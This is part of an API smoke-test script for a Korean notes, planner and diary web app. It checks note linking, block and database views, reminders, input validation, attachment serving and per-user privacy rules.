  const L = [{ id: "1", period: "D:2026-10-21", done: 0, sort: 2 }, { id: "2", period: "D:2026-10-10", due: "2026-10-20", done: 0, status: "doing", sort: 1, project: "논문", priority: "max" },
    { id: "3", period: "D:2026-10-21", done: 1, done_at: new Date(2026, 9, 20).getTime(), status: "done", project: "영어" }, { id: "4", period: "D:2026-10-30", due: "2026-10-25", done: 0, status: "gone", subtasks: [{ t: "검토", d: 1 }, { t: "b", d: 0 }] }];
  const k = M.kpis(L, t);
  ok(k.open === 3 && k.dueWeek === 2 && k.late === 1 && k.doneWeek === 1 && k.projects === 1, "board model: KPIs (open · due this week · late · done this week)");
  const ids3 = ["todo", "doing", "done"];
  ok(M.colOf(L[0], ids3) === "todo" && M.colOf(L[1], ids3) === "doing" && M.colOf(L[2], ids3) === "done" && M.colOf(L[3], ids3) === "todo", "board model: column of a card (unknown column → 할 일)");
  ok(M.filterList(L, { range: "today" }, t).map((x) => x.id).join() === "1,2,3" && M.filterList(L, { range: "week" }, t).map((x) => x.id).join() === "1,2,3,4", "board model: 오늘 / 이번 주 (late shows in both)");
  ok(M.filterList(L, { project: "-" }, t).length === 2 && M.filterList(L, { prio: "urgent" }, t).length === 1 && M.filterList(L, { q: "검토" }, t)[0]?.id === "4" && M.filterList(L, { kpi: "late" }, t)[0]?.id === "2", "board model: project · priority · search (subtasks) · KPI filter");
  ok(M.sortBetween(1, 3) === 2 && M.sortBetween(null, 10) < 10 && M.sortBetween(10, null) > 10 && M.sortBetween(null, null, 99) === 99 && M.sortBetween(4, 4) > 4, "board model: sort between neighbours");
  ok(M.subProgress(L[3]).join("/") === "1/2" && M.tagColor("논문") === M.tagColor("논문") && M.tagColor("논문", { 논문: "teal" }) === "teal", "board model: subtask progress · stable tag colours");
  const U = [{ id: "u1", period: "B:", done: 0 }, { id: "u2", period: "B:", done: 1, done_at: t.getTime() }, { id: "u3", period: "B:", done: 0, due: "2026-10-21" }];
  ok(M.dayOf(U[0]) === null && M.whenOf(U[0]) === null && M.filterList(U, { range: "all" }, t).length === 3 && M.filterList(U, { range: "today" }, t).map((x) => x.id).join() === "u2,u3" && M.filterList(U, { range: "week" }, t).map((x) => x.id).join() === "u2,u3", "board model: undated shows in 전체 only (finished today or due today also in 오늘 / 이번 주)");
  for (const x of [bp, bd, old, timed, far, farNo]) await call("a", "DELETE", "/plans/" + x.id);
});

// ---------- 노트 우클릭 메뉴 (note-menu.js) — 이름 바꾸기는 내 다른 노트의 [[링크]] 도 · 지우면 하위는 한 칸 위로 · 내 하위 아래로 옮기기는 400 ----------
await section("note-menu", async () => {
  const T = (s) => `${s} ${tag}`, OLD = T("옛 이름"), NEW = T("새 이름");
  const add = async (who, b) => (await call(who, "POST", "/notes", b)).data?.note?.id;
  const x = await add("a", { title: OLD, body: "본문" });
  const l1 = await add("a", { title: T("링크 1"), body: `앞 [[${OLD}]] 과 [[${OLD}|별칭]] · [[${OLD}#절]] · [[ ${OLD.toUpperCase()} ]] · [[${OLD} 아님]] 끝` });
  const l2 = await add("a", { title: T("링크 2"), blocks: { v: 1, blocks: [{ type: "paragraph", text: `블록 속 [[${OLD}]]` }, { type: "page", props: { note_id: x, title: OLD } }] } });
  const bo = await add("b", { title: T("남의 노트"), body: `[[${OLD}]] 은 b 의 것` });
  r = await call("a", "PUT", "/notes/" + x, { title: NEW });
  ok(r.status === 200 && r.data.note.title === NEW && r.data.relinked?.length === 2 && [l1, l2].every((id) => r.data.relinked.includes(id)), `rename: relinks my other notes (${r.data?.relinked?.length})`);
  r = await call("a", "GET", "/notes/" + l1); const b1 = r.data.note.body;
  ok(b1 === `앞 [[${NEW}]] 과 [[${NEW}|별칭]] · [[${NEW}#절]] · [[${NEW}]] · [[${OLD} 아님]] 끝`, "rename: [[old]] · [[old|alias]] · [[old#h]] · [[ OLD ]] → new title, a longer title stays");
  r = await call("a", "GET", "/notes/" + l2); const d2 = JSON.parse(r.data.note.blocks).blocks;
  ok(d2[0].text === `블록 속 [[${NEW}]]` && d2[1].props.title === NEW && r.data.note.body.includes(`[[${NEW}]]`) && !r.data.note.body.includes(OLD), "rename: block text · sub-page block title · body mirror follow");
  r = await call("a", "GET", "/notes/" + x); ok([l1, l2].every((id) => r.data.backlinks.some((y) => y.id === id)), "rename: backlinks follow (note_links refreshed)");
  r = await call("a", "GET", "/notes/" + l1 + "/versions"); const v1 = r.data.versions?.[0];
  r = v1 ? await call("a", "GET", `/notes/${l1}/versions/${v1.id}`) : { data: {} };
  ok(r.data.version?.body?.includes(`[[${OLD}|별칭]]`), "rename: linking note keeps its old text in page history");
  r = await call("b", "GET", "/notes/" + bo); ok(r.data.note.body === `[[${OLD}]] 은 b 의 것`, "rename: other users' notes untouched");
  // 지우기: 하위는 지운 노트의 부모 밑으로 (예전엔 맨 위로 흩어졌어요)
  const g = await add("a", { title: T("조부모"), body: "" }), p = await add("a", { title: T("부모"), body: "", parent_id: g });
  const c1 = await add("a", { title: T("자식 1"), body: "", parent_id: p }), c2 = await add("a", { title: T("자식 2"), body: "", parent_id: p });
  r = await call("b", "DELETE", "/notes/" + p); ok(r.status === 404, "delete: other user's note → 404");
  r = await call("a", "DELETE", "/notes/" + p);
  const par = async (id) => (await call("a", "GET", "/notes/" + id)).data?.note?.parent_id;
  ok(r.status === 200 && await par(c1) === g && await par(c2) === g, "delete: children move up to the deleted note's parent");
  r = await call("a", "DELETE", "/notes/" + p); ok(r.status === 404, "delete: twice → 404");
  // 옮기기: 내 하위 · 그 아래로는 400, 형제 밑 · 맨 위는 돼요
  const gc = await add("a", { title: T("손자"), body: "", parent_id: c1 });
  r = await call("a", "PUT", "/notes/" + g, { parent_id: c1 }); ok(r.status === 400, "move: under own child → 400");
  r = await call("a", "PUT", "/notes/" + g, { parent_id: gc }); ok(r.status === 400 && await par(g) === null, "move: under own grandchild → 400 (nothing changed)");
  r = await call("a", "PUT", "/notes/" + g, { parent_id: bo }); ok(r.status === 404, "move: under other user's note → 404");
  r = await call("a", "PUT", "/notes/" + c2, { parent_id: c1 }); ok(r.status === 200 && r.data.note.parent_id === c1, "move: under a sibling");
  r = await call("a", "PUT", "/notes/" + c1, { parent_id: null }); ok(r.status === 200 && r.data.note.parent_id === null, "move: to the top level");
  r = await call("a", "GET", "/notes/" + c1); ok(r.data.crumbs.length === 0 && r.data.children.length === 2, "move: top-level note keeps its children");
  r = await call("a", "DELETE", "/notes/" + c1); ok(r.status === 200 && await par(gc) === null && await par(c2) === null, "delete: children of a top-level note become top-level");
});
// ---------- 블록 노트 (docs/blocks-schema.md): 블록 저장 → body 마크다운 사본 · 링크 · 태그 ----------
await section("blocks", async () => {
  const doc = { v: 1, blocks: [
    { id: "b_1", type: "h2", text: "블록 제목", props: {}, children: [] },
    { id: "b_2", type: "toggle", text: "접기", props: {}, children: [{ id: "b_3", type: "paragraph", text: "안쪽 [[자료구조]] #블록태그", props: {}, children: [] }] },
    { id: "b_4", type: "callout", text: "팁", props: { icon: "🔥" }, children: [] },
  ] };
  r = await call("a", "POST", "/notes", { title: "블록 노트 " + tag, blocks: doc });
  const bn = r.data?.note?.id;
  ok(r.status === 201 && /<details><summary>접기<\/summary>/.test(r.data.note.body) && /> \[!note\] 🔥 팁/.test(r.data.note.body), "blocks: create → body mirror (toggle · callout)");
  r = await call("a", "GET", "/notes/" + n1); ok(r.data.backlinks.some((x) => x.id === bn), "blocks: [[link]] inside a toggle indexed as backlink");
  r = await call("a", "GET", "/notes/" + bn); ok(r.data.tags.includes("블록태그") && JSON.parse(r.data.note.blocks).blocks.length === 3 && r.data.note.kind === "page", "blocks: GET returns blocks · kind · tags");
  const base = r.data.note.updated_at;
  doc.blocks[1].children[0].text = "링크 없음";
  r = await call("a", "PUT", "/notes/" + bn, { blocks: doc, base_updated_at: base }); ok(r.status === 200 && !/자료구조/.test(r.data.note.body), "blocks: PUT regenerates mirror");
  r = await call("a", "GET", "/notes/" + n1); ok(!r.data.backlinks.some((x) => x.id === bn), "blocks: removed link un-indexed");
  r = await call("a", "PUT", "/notes/" + bn, { blocks: doc, base_updated_at: base }); ok(r.status === 409 && r.data.note?.id === bn, "blocks: stale base_updated_at → 409");
  r = await call("a", "PUT", "/notes/" + bn, { blocks: { v: 1, blocks: [{ type: "divider", children: [{ type: "paragraph" }] }] } }); ok(r.status === 400, "blocks: children on divider → 400");
  r = await call("a", "PUT", "/notes/" + bn, { blocks: { v: 1, blocks: [{ type: "nope" }] } }); ok(r.status === 400, "blocks: unknown type → 400");
  r = await call("a", "PUT", "/notes/" + bn, { blocks: { v: 2, blocks: [] } }); ok(r.status === 400, "blocks: bad version → 400");
  r = await call("a", "PUT", "/notes/" + bn, { body: "그냥 마크다운" }); ok(r.status === 200 && r.data.note.blocks === null, "blocks: markdown save drops blocks");
  r = await call("a", "PUT", "/notes/" + bn, { blocks: doc }); r = await call("a", "POST", "/notes/" + bn + "/link", { title: "알고리즘" });
  r = await call("a", "GET", "/notes/" + bn); ok(r.data.note.blocks === null && /\[\[알고리즘\]\]/.test(r.data.note.body), "blocks: body-only write elsewhere drops stale blocks");
  // 색 (schema v2): 글자 색 · 형광펜은 text 안 태그 그대로, 블록 색은 props.color
  r = await call("a", "POST", "/notes", { title: "색 노트 " + tag, blocks: { v: 1, blocks: [{ type: "paragraph", text: 'a <span class="c-red">빨강</span> <mark class="bg-yellow">노랑</mark>', props: { color: "blue_background" } }, { type: "h2", text: "x", props: { color: "hotpink" } }] } });
  { const bl = JSON.parse(r.data.note.blocks).blocks; ok(r.status === 201 && /<span class="c-red">빨강<\/span>/.test(r.data.note.body) && bl[0].props.color === "blue_background" && !bl[1].props.color, "colors: inline spans kept in mirror · block color kept · bad color dropped"); }
  // 데이터베이스: 만들기 · 행(하위 노트 + props) · 스키마 · 보기
  r = await call("a", "POST", "/notes", { title: "할 일 DB " + tag, kind: "database" });
  const db = r.data?.note?.id, schema = r.data?.note?.db ? JSON.parse(r.data.note.db) : null;
  ok(r.status === 201 && r.data.note.kind === "database" && schema.props[0].type === "status" && schema.views.some((v) => v.type === "board"), "db: create with default schema + table/board views");
  r = await call("a", "POST", "/notes", { title: "제목 없음", parent_id: db, props: { status: "진행 중", date: "2026-10-13", tags: ["a", "b"], bogus: 1 }, unique_title: true });
  const row1 = r.data?.note?.id;
  ok(r.status === 201 && JSON.parse(r.data.note.props).status === "진행 중" && !("bogus" in JSON.parse(r.data.note.props)), "db: create row with props (unknown keys dropped)");
  r = await call("a", "POST", "/notes", { title: "제목 없음", parent_id: db, unique_title: true }); const row2 = r.data?.note?.id;
  ok(r.status === 201 && r.data.note.title !== "제목 없음", "db: unique_title adds a suffix");
  r = await call("a", "PUT", "/notes/" + row1, { props: { status: "완료", date: "bad" } }); const p1 = JSON.parse(r.data.note.props);
  ok(r.status === 200 && p1.status === "완료" && p1.date === "2026-10-13" && p1.tags.length === 2, "db: update row props (merge, bad date ignored)");
  r = await call("a", "GET", "/notes/" + db); ok(r.data.children.length === 2 && r.data.children.some((c) => c.props && JSON.parse(c.props).status === "완료") && /\| \[\[제목 없음\]\] \| 완료 \|/.test(r.data.note.body), "db: GET returns rows · body mirror table");
  r = await call("a", "PUT", "/notes/" + n1, { props: { status: "완료" } }); ok(r.status === 400, "db: props on a non-row → 400");
  schema.views.push({ id: "v3", name: "By status", type: "board", group_by: "status" });
  schema.props.push({ key: "done", name: "Done", type: "checkbox" });
  r = await call("a", "PUT", "/notes/" + db, { db: schema }); ok(r.status === 200 && JSON.parse(r.data.note.db).views.length === 3, "db: edit schema / views");
  schema.views[0].filters = [{ prop: "status", op: "is", value: "완료" }, { prop: "nope", op: "is", value: "x" }, { prop: "title", op: "bogus" }, { prop: "title", op: "is_not_empty" }];
  schema.views[0].sorts = [{ prop: "date", dir: "desc" }]; schema.views[0].group_by = "tags";
  schema.views.push({ id: "vc", name: "Cal", type: "calendar" });
  r = await call("a", "PUT", "/notes/" + db, { db: schema }); { const v = JSON.parse(r.data.note.db).views; ok(v[0].filters.length === 2 && v[0].filters[1].op === "not_empty" && v[0].sorts[0].dir === "desc" && v[0].group_by === "tags" && v.find((x) => x.id === "vc")?.date_prop === "date", "db: view filters (bad ones dropped) · sorts · table group · calendar date_by saved"); }
  { const { applyView } = await import("../public/js/blocks/md.js"); /* same function as dbview.js (re-export) */ const sc = JSON.parse(r.data.note.db); const rs = [{ title: "a", props: { status: "완료", date: "2026-01-02" } }, { title: "b", props: { status: "시작 전" } }, { title: "c", props: { status: "완료", date: "2026-03-01" } }];
    ok(applyView(rs, sc, sc.views[0]).map((x) => x.title).join() === "c,a", "db: applyView filters AND + sorts"); }
  r = await call("a", "GET", "/notes"); ok(!r.data.notes.some((x) => x.id === row1) && r.data.notes.some((x) => x.id === db), "db: rows hidden from the notes list (shown under their DB)");
  r = await call("a", "PUT", "/notes/" + db, { db: { props: [{ key: "Bad Key", type: "text" }] } }); ok(r.status === 400, "db: bad prop key → 400");
  r = await call("a", "DELETE", "/notes/" + row2); r = await call("a", "GET", "/notes/" + db); ok(r.data.children.length === 1, "db: delete row");
  r = await call("b", "PUT", "/notes/" + row1, { props: { status: "시작 전" } }); ok(r.status === 404, "db: other user cannot edit rows");
  // 보기: 필터 · 정렬 · 묶기 · 달력 (서버가 검증해요)
  const s2 = JSON.parse((await call("a", "GET", "/notes/" + db)).data.note.db);
  s2.views[0].filters = [{ prop: "status", op: "is", value: "완료" }, { prop: "date", op: "after", value: "2026-01-01" }, { prop: "status", op: "gt", value: 3 }, { prop: "nope", op: "is", value: "x" }, { prop: "date", op: "before", value: "bad" }];
  s2.views[0].sorts = [{ prop: "date", dir: "desc" }, { prop: "title", dir: "up" }, { prop: "date", dir: "asc" }];
  s2.views[0].group_by = "tags";
  s2.views.push({ id: "cal", name: "Calendar", type: "calendar", date_prop: "date" }, { id: "cal2", name: "C2", type: "calendar", date_prop: "status" });
  r = await call("a", "PUT", "/notes/" + db, { db: s2 }); const vs = JSON.parse(r.data?.note?.db || "{}").views || [];
  ok(r.status === 200 && JSON.stringify(vs[0].filters) === JSON.stringify([{ prop: "status", op: "is", value: "완료" }, { prop: "date", op: "after", value: "2026-01-01" }])
    && JSON.stringify(vs[0].sorts) === JSON.stringify([{ prop: "date", dir: "desc" }, { prop: "title", dir: "asc" }]) && vs[0].group_by === "tags", "db views: filters/sorts/group saved, bad ones dropped");
  ok(vs.find((v) => v.id === "cal")?.date_prop === "date" && vs.find((v) => v.id === "cal2")?.date_prop === "date", "db views: calendar date_prop validated (non-date → first date prop)");
  r = await call("a", "GET", "/notes/" + db); ok(JSON.parse(r.data.note.db).views[0].filters.length === 2, "db views: persisted");
  const rows = [{ id: 1, title: "b", props: { status: "완료", date: "2026-03-01" } }, { id: 2, title: "a", props: { status: "완료", date: "2026-05-01" } }, { id: 3, title: "c", props: { status: "시작 전", date: "2026-06-01" } }, { id: 4, title: "d", props: { status: "완료" } }];
  const shown = applyView(rows, JSON.parse(r.data.note.db), JSON.parse(r.data.note.db).views[0]).map((x) => x.id);
  ok(shown.join() === "2,1", "db views: applyView filters (AND) + sorts → " + shown.join());
  ok(applyView(rows, { props: s2.props }, { sorts: [{ prop: "date", dir: "asc" }] }).map((x) => x.id).join() === "1,2,3,4", "db views: empty values sort last");
  // 달력에서 카드를 다른 날로 옮기면 날짜 속성이 바뀌어요
  r = await call("a", "PUT", "/notes/" + row1, { props: { date: "2026-10-20" } }); ok(r.status === 200 && JSON.parse(r.data.note.props).date === "2026-10-20", "db calendar: move card → date prop updated");
  // 알림: props._remind → remind_at, 크론(매시) 이 보내고, 서비스 워커가 한 번만 가져가요
  ok(remindAt({ date: "2026-10-20", _remind: { prop: "date", time: "09:00" } }) === Date.parse("2026-10-20T00:00:00Z"), "reminder: remind_at = date + time in KST");
  const T0 = Date.parse("2026-10-20T00:00:00Z");
  ok(isDue({ remind_at: T0 }, T0 + 1) && !isDue({ remind_at: T0 }, T0 - 1) && !isDue({ remind_at: T0, reminded_at: 1 }, T0 + 1) && !isDue({ remind_at: T0 }, T0 + 27 * 3600e3), "reminder: due selection (past · unsent · not too late)");
  r = await call("a", "PUT", "/notes/" + row1, { props: { _remind: { prop: "date", time: "09:00" } } });
  ok(r.status === 200 && r.data.note.remind_at === T0 && JSON.parse(r.data.note.props)._remind.time === "09:00", "reminder: saved on row");
  r = await call("a", "PUT", "/notes/" + row1, { props: { _remind: { prop: "status", time: "09:00" } } }); ok(!JSON.parse(r.data.note.props)._remind && r.data.note.remind_at === null, "reminder: non-date prop rejected (cleared)");
  r = await call("a", "PUT", "/notes/" + row1, { props: { _remind: { prop: "date", time: "25:99" } } }); ok(JSON.parse(r.data.note.props)._remind.time === "09:00", "reminder: bad time → 09:00");
  r = await call("a", "POST", "/reminders/run?now=" + (T0 - 1000)); ok(r.status === 200 && !(r.data.sent > 0 && (await call("a", "POST", "/reminders/take")).data.reminders.some((x) => x.id === row1)), "reminder: not sent before time");
  r = await call("a", "POST", "/reminders/run?now=" + (T0 + 60e3)); ok(r.status === 200 && r.data.sent >= 1, "reminder: cron sends when due");
  r = await call("a", "POST", "/reminders/take"); ok(r.data.reminders.some((x) => x.id === row1 && x.date === "2026-10-20" && x.db_title === "할 일 DB " + tag), "reminder: owner takes it once");
  r = await call("a", "POST", "/reminders/take"); ok(!r.data.reminders.some((x) => x.id === row1), "reminder: not delivered twice");
  r = await call("b", "POST", "/reminders/take"); ok(!r.data.reminders.some((x) => x.id === row1), "reminder: other user never sees it");
  r = await call("a", "POST", "/reminders/run?now=" + (T0 + 120e3)); ok(!r.data.sent, "reminder: cron does not resend");
});
r = await call("a", "POST", "/ai/ask", { note_id: n1, question: "" }); ok(r.status === 400, "ai/ask: empty question → 400");
r = await call("a", "POST", "/ai/plan", { messages: [] }); ok(r.status === 400, "ai/plan: no messages → 400");
r = await call("a", "POST", "/ai/command", { text: "" }); ok(r.status === 400, "ai/command: empty → 400");
// 이미지 붙이기: 형식이 틀리거나 너무 많으면 AI 를 부르기 전에 400
const BAD_IMG = ["data:text/plain;base64,QUJD"];
r = await call("a", "POST", "/ai/command", { text: "넣어 줘", images: BAD_IMG }); ok(r.status === 400, "images: ai/command bad type → 400");
r = await call("a", "POST", "/ai/ask", { note_id: n1, question: "뭐야", images: BAD_IMG }); ok(r.status === 400, "images: ai/ask bad type → 400");
r = await call("a", "POST", "/ai/generate", { topic: "x", images: BAD_IMG }); ok(r.status === 400, "images: ai/generate bad type → 400");
r = await call("a", "POST", "/ai/plan", { messages: [{ role: "user", content: "계획" }], images: BAD_IMG }); ok(r.status === 400, "images: ai/plan bad type → 400");
r = await call("a", "POST", "/ai/chat", { message: "뭐야", images: Array(5).fill("data:image/png;base64,iVBORw0KGgo=") }); ok(r.status === 400, "images: ai/chat more than 4 → 400");
r = await call("a", "POST", "/ai/generate", { topic: "" }); ok(r.status === 400, "ai/generate: no topic and no image → 400");
r = await call("a", "GET", "/push/key"); ok(r.status === 200 && ("key" in r.data), "push/key: returns key or null");
r = await call("a", "POST", "/push/subscribe", { endpoint: "http://bad", keys: {} }); ok(r.status === 400, "push/subscribe: non-https endpoint → 400");
r = await call("a", "POST", "/push/subscribe", { endpoint: "https://push.example.test/sub/abc", keys: { p256dh: "x", auth: "y" } }); ok(r.status === 200, "push/subscribe: saved");
r = await call("a", "DELETE", "/push/subscribe", { endpoint: "https://push.example.test/sub/abc" }); ok(r.status === 200, "push/subscribe: removed");
if (jar.b) {
  r = await call("b", "GET", "/notes/" + n1); ok(r.status === 404, "private note hidden from b");
  await call("a", "PUT", "/notes/" + n1, { shared: true });
  r = await call("b", "GET", "/notes/" + n1); ok(r.status === 404, "note stays private even if shared (charts only between members)");
  r = await call("b", "PUT", "/notes/" + n1, { body: "hack" }); ok(r.status === 403 || r.status === 404, "b cannot edit a's note");
}
r = await call("a", "POST", "/logs", { day: "2026-09-28", at: "10:00", text: "집중 25분", kind: "focus", mins: 25 });
r = await call("a", "GET", "/logs/focus?from=2026-09-28&to=2026-09-28"); ok(r.data.days.some((d) => d.mins === 25), "focus minutes");

// ---- Dock customize (per account) ----
await section("custom", async () => {
  const at = (slot) => "/custom/" + encodeURIComponent(slot), uid = (await call("a", "GET", "/me")).data.user.id;
  const row = (slot) => d1(`SELECT css, html, js, label, icon FROM view_custom WHERE user_id = '${uid}' AND slot = '${slot}'`)[0];
  const mine = async (slot) => (await call("a", "GET", "/custom")).data.custom.find((x) => x.slot === slot);
  r = await call("a", "PUT", at("nav:brain"), { css: ".host-brain{opacity:.9}", html: "<b>hi</b>" }); ok(r.data.custom?.slot === "nav:brain", "custom saved");
  let c = await mine("nav:brain"); ok(c.css.includes("opacity") && c.html === "<b>hi</b>", "custom read");
  r = await call("b", "GET", "/custom"); ok(!r.data.custom.some((x) => x.slot === "nav:brain"), "custom private to owner");
  r = await call("a", "PUT", at("evil slot"), { css: "x" }); ok(r.status === 400, "bad custom slot rejected");
  r = await call("a", "PUT", at("nav:brain"), { css: "", html: "", label: " 머리 ", icon: "emoji:🔥" }); c = await mine("nav:brain"); ok(c.label === "머리" && c.icon === "emoji:🔥" && !c.css, "custom: name + icon only");
  await call("a", "DELETE", at("nav:brain")); ok(!(await call("a", "GET", "/custom")).data.custom.length && !row("nav:brain"), "custom reset removes the row when there is no stored js");
  // 새 js 는 받지 않아요 (옛 탭이 같이 보내도 나머지는 저장돼요)
  r = await call("a", "PUT", at("ui:me"), { css: "a{}", js: "alert(1)" }); ok(r.status === 200 && !("js" in r.data.custom) && row("ui:me").js === "", "custom: new js is not stored");
  r = await call("a", "PUT", at("ui:add"), { js: "alert(1)" }); ok(r.data.custom === null && !row("ui:add"), "custom: js alone saves nothing");
  // 예전에 저장된 js 는 저장 · 이름 바꾸기 · 비우기 · 되돌리기 뒤에도 그대로, 화면에는 안 보내요
  const OLD = "el.title = '옛 코드'; // it''s mine", keep = (msg, want) => { const x = row("nav:home"); ok(x?.js === OLD.replaceAll("''", "'") && Object.entries(want).every(([k, v]) => x[k] === v), `custom: stored js kept after ${msg}`); };
  d1(`INSERT INTO view_custom (user_id, slot, css, html, js, updated_at) VALUES ('${uid}', 'nav:home', 'p{}', '', '${OLD.replaceAll("'옛 코드'", "''옛 코드''")}', 1)`);
  c = await mine("nav:home"); ok(c.css === "p{}" && !("js" in c), "custom: stored js is not sent to the browser");
  r = await call("a", "PUT", at("nav:home"), { css: "q{}", html: "<i>x</i>", label: "", icon: "" }); ok(!("js" in r.data.custom), "custom: save answer has no js"); keep("a save", { css: "q{}", html: "<i>x</i>" });
  await call("a", "PUT", at("nav:home"), { css: "q{}", html: "<i>x</i>", js: "", label: "집", icon: "app:home" }); keep("a rename (old tab sends js: '')", { label: "집", icon: "app:home" });
  r = await call("a", "PUT", at("nav:home"), { css: " ", html: "" }); ok(r.data.custom === null, "custom: empty save clears"); keep("an empty save", { css: "", html: "", label: null, icon: null });
  ok(!(await mine("nav:home")), "custom: a row with only stored js is not listed");
  await call("a", "PUT", at("nav:home"), { css: "z{}" }); keep("saving again", { css: "z{}" });
  await call("a", "DELETE", at("nav:home")); keep("a reset", { css: "" });
  d1(`DELETE FROM view_custom WHERE user_id = '${uid}'`);
});
r = await call("a", "GET", "/files/notion-missing.png"); ok(r.status === 404, "missing file 404");
r = await call("x", "GET", "/files/notion-missing.png"); ok(r.status === 401, "files need login");
// ---- note attachments (raw PUT body, owner-only read, risky types as attachment) ----
await section("note-files", async () => {
  const raw = (who, method, path, body, type) => fetch(BASE + "/api" + path, { method, headers: { "content-type": type, "x-trio": "1", cookie: jar[who] || "" }, body });
  const nid = (await call("a", "POST", "/notes", { title: "smoke-files " + Date.now(), body: "" })).data.note.id;
  let f = await raw("b", "PUT", `/notes/${nid}/files?name=a.txt`, "hi", "text/plain"); ok(f.status === 404, "note file: other user can't upload to my note");
  f = await raw("a", "PUT", `/notes/${nid}/files?name=x.svg`, '<svg xmlns="http://www.w3.org/2000/svg"><script>1</script></svg>', "image/svg+xml");
  const svg = await f.json(); ok(f.status === 201 && !svg.image, "note file: svg uploaded, not inline");
  f = await raw("a", "GET", svg.src.slice(4)); ok(f.headers.get("content-type") === "application/octet-stream" && /^attachment/.test(f.headers.get("content-disposition")) && f.headers.get("x-content-type-options") === "nosniff", "note file: svg served as attachment");
  f = await raw("b", "GET", svg.src.slice(4)); ok(f.status === 404, "note file: other user can't read");
  f = await raw("b", "GET", "/files/" + svg.src.split("/").pop()); ok(f.status === 404, "note file: not readable via /files");
  f = await raw("a", "PUT", `/notes/${nid}/files?name=big.bin`, new Uint8Array(25 * 1024 * 1024 + 1), "application/octet-stream"); ok(f.status === 413, "note file: >25MB → 413");
  await call("a", "DELETE", "/notes/" + nid);
});
// ---- diary ----
r = await call("a", "PUT", "/diary", { day: "2026-09-28", mood: 4, body: "오늘은 괜찮았다" }); ok(r.data.diary?.mood === 4, "diary saved");
r = await call("a", "GET", "/diary?day=2026-09-28"); ok(r.data.diary?.body === "오늘은 괜찮았다", "diary read");
r = await call("b", "GET", "/diary?day=2026-09-28"); ok(r.data.diary === null, "diary private to owner");
r = await call("a", "PUT", "/diary", { day: "2026-09-28", mood: 9 }); ok(r.status === 400, "bad mood rejected");
r = await call("a", "GET", "/diary/list"); ok(r.data.entries.length === 1, "diary list");
// 일기 친구: 같은 팀이어도 아이디로 초대하고 상대가 수락하기 전엔 서로의 일기를 못 봐요
await section("diary", async () => {
  const ida = (await call("a", "GET", "/me")).data.user.id, idb = (await call("b", "GET", "/me")).data.user.id, D = "2026-09-29";
  await call("b", "PUT", "/diary", { day: D, mood: 3, body: "b 의 공개 일기", shared: true });
  r = await call("a", "GET", `/diary/of?user=${idb}&day=${D}`); ok(r.status === 403, "diary friends: same team without invite → 403");
  r = await call("a", "POST", "/diary/invite", { username: "t_a" + tag }); ok(r.status === 400, "diary friends: can't invite yourself");
  r = await call("a", "POST", "/diary/invite", { username: "nobody" + tag }); ok(r.status === 404, "diary friends: unknown id → 404");
  r = await call("a", "POST", "/diary/invite", { username: "T_B" + tag }); ok(r.status === 201 && r.data.pending === true && r.data.locked === false, "diary friends: invite by id (any case) → pending");
  r = await call("b", "GET", "/diary/circle"); ok(r.data.invites.incoming.some((x) => x.id === ida && x.at > 0) && r.data.members.length === 1 && r.data.members[0].id === idb, "diary friends: invitee sees the invite, not a friend yet");
  r = await call("a", "GET", "/diary/circle"); ok(r.data.invites.outgoing.some((x) => x.id === idb), "diary friends: inviter sees it waiting");
  r = await call("a", "GET", `/diary/of?user=${idb}&day=${D}`); ok(r.status === 403, "diary friends: still 403 while pending");
  r = await call("a", "POST", `/diary/invite/${idb}/accept`); ok(r.status === 404, "diary friends: inviter can't accept their own invite");
  r = await call("b", "POST", `/diary/invite/${ida}/accept`); ok(r.status === 200, "diary friends: invitee accepts");
  r = await call("a", "GET", `/diary/of?user=${idb}&day=${D}`); ok(r.data.diary?.body === "b 의 공개 일기", "diary friends: friend reads a shared day");
  r = await call("b", "GET", `/diary/of?user=${ida}&day=2026-09-28`); ok(r.status === 200 && r.data.diary?.private === true && r.data.diary.body === undefined, "diary friends: unshared day shows a lock only");
  r = await call("a", "POST", "/diary/invite", { username: "t_b" + tag }); ok(r.status === 409, "diary friends: already friends → 409");
  r = await call("b", "DELETE", `/diary/link/${ida}`); ok(r.status === 200, "diary friends: either side can unlink");
  r = await call("a", "GET", `/diary/of?user=${idb}&day=${D}`); ok(r.status === 403, "diary friends: 403 again after unlink");
  await call("b", "POST", "/diary/invite", { username: "t_a" + tag });
  r = await call("a", "POST", "/diary/invite", { username: "t_b" + tag }); ok(r.data.accepted === true, "diary friends: inviting each other connects at once");
  await call("a", "DELETE", `/diary/link/${idb}`);
  await call("b", "PUT", "/diary", { day: D, mood: null, body: "" });
});

// ---- 서로는 차트만 + 하루 기록 ----
await section("peers", async () => {
  const me = (await call("a", "GET", "/me")).data.user;
  const pp = (await call("a", "POST", "/plans", { scope: "day", period: "D:2026-09-28", text: "a만 아는 계획", start: "08:00", mins: 30 })).data.plan;
  r = await call("b", "GET", `/plans?periods=D:2026-09-28&user=${me.id}`); ok(r.data.plans.some((p) => p.id === pp.id && p.text === "a만 아는 계획"), "b sees a's open plans with text (plans_open, 9a605b7)");
  // 닫아 두면(plans_open = false) 친구에게는 빈 목록 + closed — 예전 '모양만 보기' 검사를 이걸로 바꿨어요 (2026-10-26)
  await call("a", "PATCH", "/me", { plans_open: false });
  r = await call("b", "GET", `/plans?periods=D:2026-09-28&user=${me.id}`); ok(r.data.closed === true && r.data.plans.length === 0, "b sees nothing when a's plans are closed");
  await call("a", "PATCH", "/me", { plans_open: true });
  r = await call("b", "GET", `/logs?day=2026-09-28&user=${me.id}`); ok(r.status === 403, "b cannot read a's logs");
  // 연간 히트맵도 계획을 닫아 둔(not open) 친구 것은 못 봐요 (GET /plans 와 같은 규칙)
  r = await call("b", "GET", `/plans/heatmap?year=2026&user=${me.id}`); ok(r.status === 200 && !r.data.closed && r.data.days.some((d) => d.period === "D:2026-09-28"), "heatmap: b sees a's daily counts while open");
  await call("a", "PATCH", "/me", { plans_open: false });
  r = await call("b", "GET", `/plans/heatmap?year=2026&user=${me.id}`); ok(r.status === 200 && r.data.closed === true && r.data.days.length === 0, "heatmap: closed plans → no counts for b");
  r = await call("a", "GET", "/plans/heatmap?year=2026"); ok(r.status === 200 && r.data.days.some((d) => d.period === "D:2026-09-28"), "heatmap: a still sees own counts while closed");
  await call("a", "PATCH", "/me", { plans_open: true });
  r = await call("a", "POST", "/records", { day: "2026-09-28" }); ok(r.status === 200 && r.data.record.total >= 1, "a saves a day record");
  r = await call("a", "GET", "/records?day=2026-09-28"); ok(r.data.record?.data.plans.some((p) => p.text === "a만 아는 계획"), "record keeps plan text for owner");
